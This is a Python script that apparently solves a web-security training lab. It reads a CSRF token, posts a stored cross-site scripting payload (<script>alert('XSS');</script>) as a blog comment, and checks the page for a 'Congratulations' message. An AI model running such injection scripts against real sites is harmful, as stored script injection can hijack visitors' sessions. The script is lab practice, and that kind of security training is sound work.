import requests
import sys
import urllib3
import time
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def get_csrf_token(s, url):
    r = s.get(url + "/post?postId=8", verify=False, proxies=proxies)
    soup = BeautifulSoup(r.text, "html.parser")
    token = soup.find("input", {"name": "csrf"})
    if token:
        return token["value"]
    return None

def xss(s, url):
    payload = "<script>alert('XSS');</script>"
    csrf = get_csrf_token(s, url)
    data = {"csrf": f"{csrf}", "postId": "8", "comment": "<script>alert('XSS');</script>\t\r\n", "name": "test", "email": "test@test.com", "website": ''}
    r = s.post(url + f"/post/comment", verify=False, data=data, proxies=proxies, timeout=10)
    print("[*] Performing stored XSS to trigger an alert") 
    print(f"[+] Payload is: {payload}")
    return True

def check_solved(s, url, retries=3, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False    

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    xss(s, url)
    check_solved(s, url)

if __name__ == "__main__":
    main()